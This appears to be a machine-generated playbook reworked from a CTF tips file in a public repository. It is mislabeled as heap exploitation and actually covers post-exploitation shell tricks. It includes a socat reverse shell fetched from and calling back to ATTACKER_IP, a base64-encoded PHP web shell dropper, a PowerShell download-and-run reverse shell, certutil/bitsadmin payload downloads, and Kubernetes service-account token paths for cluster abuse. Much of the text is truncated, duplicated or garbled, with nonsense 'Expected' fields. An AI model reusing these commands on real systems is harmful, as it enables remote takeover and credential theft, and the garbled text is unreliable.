# Tips and Tricks - Kubernetes

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C214A1F24072556D`
> Repository: ChrisPritchard/ctf-writeups
> Original path: TIPS-AND-TRICKS.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/TIPS-AND-TRICKS.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Unknown
**Difficulty:** 

## Description

HackTricks by Carlos Polop (same guy behind linpeas) Binary Exploitation notes Heap Exploitation My GDB tips and tricks Payload All The Things Revshells - a rev shell generator GTFObins - linux privesc via living off the land LOLBAS - same as above but for windows WADComs - AD stuff StegOnline - beyond simple steghide Static linux binaries (copy /usr/share/nmap/nmap-services over as well for nmap) PHP Webshell Archive - some cool ones in here that do more than cmd passthru

## Concept

HackTricks by Carlos Polop (same guy behind linpeas) Binary Exploitation notes Heap Exploitation My GDB tips and tricks Payload All The Things Revshells - a rev shell generator GTFObins - linux privesc via living off the land LOLBAS - same as above but for windows WADComs - AD stuff StegOnline - beyond simple steghide Static linux binaries (copy /usr/share/nmap/nmap-services over as well for nmap) PHP Webshell Archive - some cool ones in here that do more than cmd passthru

## Objective

Apply the documented Downloading files with windows (or linux missing curl/wget) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Shell tricks
- Shell tricks (command 2)
- Web shells
- Web shells (command 2)
- making a bad reverse shell better:
- PHP one liner:
- without the use of powershell or anything clever. great for pulling files off my attacker machine
- Downloading files with windows (or linux missing curl/wget)
- Steps to get kubectl:
- Kubernetes

## Tools

nmap, burpsuite, sqlmap, curl, wget, netcat, socat, python, gdb, file, steghide, tcpdump, john, hydra

## Phases

### exploitation: Shell tricks

making a bad reverse shell better: python -c 'import pty; pty.spawn("/bin/bash")' also if python3 is required: python3 -c 'import pty; pty.spawn("/bin/bash")' if the shell is doing that weird echoing thing, then after running the above, the following can fix this: the above also prevents Ctrl + C killing the reverse shell. if the shell dies, your shell will be boned as no commands sent will be returned. to fix this: type reset and press enter (Thanks TryHackMe) if python, perl etc are not availa

```bash
export TERM=xterm
Ctrl + Z
stty raw -echo; fg
```

**Expected:** returned.

### exploitation: Shell tricks (command 2)

making a bad reverse shell better: python -c 'import pty; pty.spawn("/bin/bash")' also if python3 is required: python3 -c 'import pty; pty.spawn("/bin/bash")' if the shell is doing that weird echoing thing, then after running the above, the following can fix this: the above also prevents Ctrl + C killing the reverse shell. if the shell dies, your shell will be boned as no commands sent will be returned. to fix this: type reset and press enter (Thanks TryHackMe) if python, perl etc are not availa

```bash
wget -q http://ATTACKER_IP:8000/socat -O /tmp/socat; chmod +x /tmp/socat; /tmp/socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444
export TERM=xterm-256color
export SHELL=bash
```

**Expected:** returned.

### exploitation: Web shells

PHP one liner: "; $cmd = ($_REQUEST['cmd']); system($cmd); echo ""; die; }?> Tighter: &1'); ?> No quotes: PHP interactive shell: shell above emitted to a file via base64:

Documented artifact:
">

document.getElementById("cmd").focus();

### exploitation: Web shells (command 2)

PHP one liner: "; $cmd = ($_REQUEST['cmd']); system($cmd); echo ""; die; }?> Tighter: &1'); ?> No quotes: PHP interactive shell: shell above emitted to a file via base64:

```bash
echo %50%47%5a%76%63%6d%30%67%62%57%56%30%61%47%39%6b%50%53%4a%48%52%56%51%69%49%47%35%68%62%57%55%39%49%6a%77%2f%63%47%68%77%49%47%56%6a%61%47%38%67%59%6d%46%7a%5a%57%35%68%62%57%55%6f%4a%46%39%54%52%56%4a%57%52%56%4a%62%4a%31%42%49%55%46%39%54%52%55%78%47%4a%31%30%70%4f%79%41%2f%50%69%49%2b%43%6a%78%70%62%6e%42%31%64%43%42%30%65%58%42%6c%50%53%4a%55%52%56%68%55%49%69%42%75%59%57%31%6c%50%53%4a%6a%62%57%51%69%49%47%6c%6b%50%53%4a%6a%62%57%51%69%49%48%4e%70%65%6d%55%39%49%6a%67%77%49%6a%34%4b%50%47%6c%75%63%48%56%30%49%48%52%35%63%47%55%39%49%6c%4e%56%51%6b%31%4a%56%43%49%67%64%6d%46%73%64%57%55%39%49%6b%56%34%5a%57%4e%31%64%47%55%69%50%67%6f%38%4c%32%5a%76%63%6d%30%2b%43%6a%78%77%63%6d%55%2b%43%6a%77%2f%63%47%68%77%43%69%41%67%49%43%42%70%5a%69%68%70%63%33%4e%6c%64%43%67%6b%58%30%64%46%56%46%73%6e%59%32%31%6b%4a%31%30%70%4b%51%6f%67%49%43%41%67%65%77%6f%67%49%43%41%67%49%43%41%67%49%48%4e%35%63%33%52%6c%62%53%67%6b%58%30%64%46%56%46%73%6e%59%32%31%6b%4a%31%30%70%4f%77%6f%67%49%43%41%67%66%51%6f%2f%50%67%6f%38%4c%33%42%79%5a%54%34%4b%50%48%4e%6a%63%6d%6c%77%64%44%35%6b%62%32%4e%31%62%57%56%75%64%43%35%6e%5a%58%52%46%62%47%56%74%5a%57%35%30%51%6e%6c%4a%5a%43%67%69%59%32%31%6b%49%69%6b%75%5a%6d%39%6a%64%58%4d%6f%4b%54%73%38%4c%33%4e%6a%63%6d%6c%77%64%44%34%3d | base64 -d > shell.php
```

### analysis: Downloading files with windows (or linux missing curl/wget)

without the use of powershell or anything clever. great for pulling files off my attacker machine bitsadmin approach: with powershell (first also invokes a script, in this case Invoke-PowerShellTcp from Nishang): println "powershell iex (New-Object Net.WebClient).DownloadString('http://{target_ip}:8000/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress {target_ip} -Port 4444".execute().text powershell "(New-Object System.Net.WebClient).Downloadfile('http://{target_ip}:8000/c

**Expected:** certutil.exe -urlcache -split -f "http://{target_ip}:8000/callhome.exe" callhome.exe
certutil.exe -urlcache -split -f "http://{target_ip}:8000/callhome2.exe" callhome2.exe
certutil.exe -urlcache -split -f "http://{target_ip}:8000/winPEAS.bat" winPEAS.bat
...
bitsadmin.exe /transfer /Download /priority Foreground https://downloadsrv/10mb.zip c:\\10mb.zip
...
function __curl() {
  read proto server path /dev/tcp/${HOST}/$PORT
  echo -en "GET ${DOC} HTTP/1.0\r\nHost: ${HOST}\r\n\r\n" >&3
  (while read line; do
   [[ "$line" == $'\r' ]] && break
  done && cat) &-
}

### analysis: Kubernetes

Steps to get kubectl: If you get RCE in a pod, try to find the secret token from these locations: Once you have it, run kubectl like: note the port of 6443. has also been found as 16433 for commands, finding out what your privs are would be auth can-i --list. Others, like get secrets -n [namespace] etc. Hints from (along with more) this page https://book.hacktricks.xyz/cloud-security/pentesting-kubernetes/kubernetes-enumeration

```bash
curl -LO "https://dl.k8s.io/release/$(curl -L -s https://dl.k8s.io/release/stable.txt)/bin/linux/amd64/kubectl"
sudo install -o root -g root -m 0755 kubectl /usr/local/bin/kubectl
```

### analysis: Kubernetes (command 2)

Steps to get kubectl: If you get RCE in a pod, try to find the secret token from these locations: Once you have it, run kubectl like: note the port of 6443. has also been found as 16433 for commands, finding out what your privs are would be auth can-i --list. Others, like get secrets -n [namespace] etc. Hints from (along with more) this page https://book.hacktricks.xyz/cloud-security/pentesting-kubernetes/kubernetes-enumeration

```bash
/run/secrets/kubernetes.io/serviceaccount
/var/run/secrets/kubernetes.io/serviceaccount
/secrets/kubernetes.io/serviceaccount
```

### analysis: Kubernetes (command 3)

Steps to get kubectl: If you get RCE in a pod, try to find the secret token from these locations: Once you have it, run kubectl like: note the port of 6443. has also been found as 16433 for commands, finding out what your privs are would be auth can-i --list. Others, like get secrets -n [namespace] etc. Hints from (along with more) this page https://book.hacktricks.xyz/cloud-security/pentesting-kubernetes/kubernetes-enumeration

Documented artifact:
kubectl --token=<REDACTED_SECRET> token) --server=https://{target_ip}:6443 --insecure-skip-tls-verify=true [commands]

### analysis: Recognize Shell tricks

making a bad reverse shell better:

### exploitation: Shell tricks

Apply the documented shell tricks technique with challenge-specific parameters and inspect the result.

```bash
export TERM=xterm
Ctrl + Z
stty raw -echo; fg
```

### analysis: Shell tricks (implementation 2)

Apply the documented shell tricks technique with challenge-specific parameters and inspect the result.

```bash
wget -q http://ATTACKER_IP:8000/socat -O /tmp/socat; chmod +x /tmp/socat; /tmp/socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444
export TERM=xterm-256color
export SHELL=bash
```

### analysis: Recognize Web shells

PHP one liner:

### exploitation: Web shells

Apply the documented web shells technique with challenge-specific parameters and inspect the result.

Documented artifact:
">

document.getElementById("cmd").focus();

### analysis: Web shells (implementation 2)

Apply the documented web shells technique with challenge-specific parameters and inspect the result.

```bash
echo %50%47%5a%76%63%6d%30%67%62%57%56%30%61%47%39%6b%50%53%4a%48%52%56%51%69%49%47%35%68%62%57%55%39%49%6a%77%2f%63%47%68%77%49%47%56%6a%61%47%38%67%59%6d%46%7a%5a%57%35%68%62%57%55%6f%4a%46%39%54%52%56%4a%57%52%56%4a%62%4a%31%42%49%55%46%39%54%52%55%78%47%4a%31%30%70%4f%79%41%2f%50%69%49%2b%43%6a%78%70%62%6e%42%31%64%43%42%30%65%58%42%6c%50%53%4a%55%52%56%68%55%49%69%42%75%59%57%31%6c%50%53%4a%6a%62%57%51%69%49%47%6c%6b%50%53%4a%6a%62%57%51%69%49%48%4e%70%65%6d%55%39%49%6a%67%77%49%6a%34%4b%50%47%6c%75%63%48%56%30%49%48%52%35%63%47%55%39%49%6c%4e%56%51%6b%31%4a%56%43%49%67%64%6d%46%73%64%57%55%39%49%6b%56%34%5a%57%4e%31%64%47%55%69%50%67%6f%38%4c%32%5a%76%63%6d%30%2b%43%6a%78%77%63%6d%55%2b%43%6a%77%2f%63%47%68%77%43%69%41%67%49%43%42%70%5a%69%68%70%63%33%4e%6c%64%43%67%6b%58%30%64%46%56%46%73%6e%59%32%31%6b%4a%31%30%70%4b%51%6f%67%49%43%41%67%65%77%6f%67%49%43%41%67%49%43%41%67%49%48%4e%35%63%33%52%6c%62%53%67%6b%58%30%64%46%56%46%73%6e%59%32%31%6b%4a%31%30%70%4f%77%6f%67%49%43%41%67%66%51%6f%2f%50%67%6f%38%4c%33%42%79%5a%54%34%4b%50%48%4e%6a%63%6d%6c%77%64%44%35%6b%62%32%4e%31%62%57%56%75%64%43%35%6e%5a%58%52%46%62%47%56%74%5a%57%35%30%51%6e%6c%4a%5a%43%67%69%59%32%31%6b%49%69%6b%75%5a%6d%39%6a%64%58%4d%6f%4b%54%73%38%4c%33%4e%6a%63%6d%6c%77%64%44%34%3d | base64 -d > shell.php
```

### analysis: Recognize Downloading files with windows (or linux missing curl/wget)

without the use of powershell or anything clever. great for pulling files off my attacker machine

### exploitation: Downloading files with windows (or linux missing curl/wget)

Apply the documented downloading files with windows (or linux missing curl/wget) technique with challenge-specific parameters and inspect the result.

**Expected:** certutil.exe -urlcache -split -f "http://{target_ip}:8000/callhome.exe" callhome.exe
certutil.exe -urlcache -split -f "http://{target_ip}:8000/callhome2.exe" callhome2.exe
certutil.exe -urlcache -split -f "http://{target_ip}:8000/winPEAS.bat" winPEAS.bat

### analysis: Downloading files with windows (or linux missing curl/wget) (implementation 2)

Apply the documented downloading files with windows (or linux missing curl/wget) technique with challenge-specific parameters and inspect the result.

**Expected:** bitsadmin.exe /transfer /Download /priority Foreground https://downloadsrv/10mb.zip c:\\10mb.zip

### analysis: Recognize Kubernetes

Steps to get kubectl:

### exploitation: Kubernetes

Apply the documented kubernetes technique with challenge-specific parameters and inspect the result.

```bash
curl -LO "https://dl.k8s.io/release/$(curl -L -s https://dl.k8s.io/release/stable.txt)/bin/linux/amd64/kubectl"
sudo install -o root -g root -m 0755 kubectl /usr/local/bin/kubectl
```

### analysis: Kubernetes (implementation 2)

Apply the documented kubernetes technique with challenge-specific parameters and inspect the result.

```bash
/run/secrets/kubernetes.io/serviceaccount
/var/run/secrets/kubernetes.io/serviceaccount
/secrets/kubernetes.io/serviceaccount
```

### analysis: Kubernetes (implementation 3)

Apply the documented kubernetes technique with challenge-specific parameters and inspect the result.

Documented artifact:
kubectl --token=<REDACTED_SECRET> token) --server=https://{target_ip}:6443 --insecure-skip-tls-verify=true [commands]

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `TIPS-AND-TRICKS.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/TIPS-AND-TRICKS.md
- Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/TIPS-AND-TRICKS.md#shell-tricks
- Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/TIPS-AND-TRICKS.md#web-shells
- Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/TIPS-AND-TRICKS.md#downloading-files-with-windows-or-linux-missing-curlwget
- Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/TIPS-AND-TRICKS.md#kubernetes

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
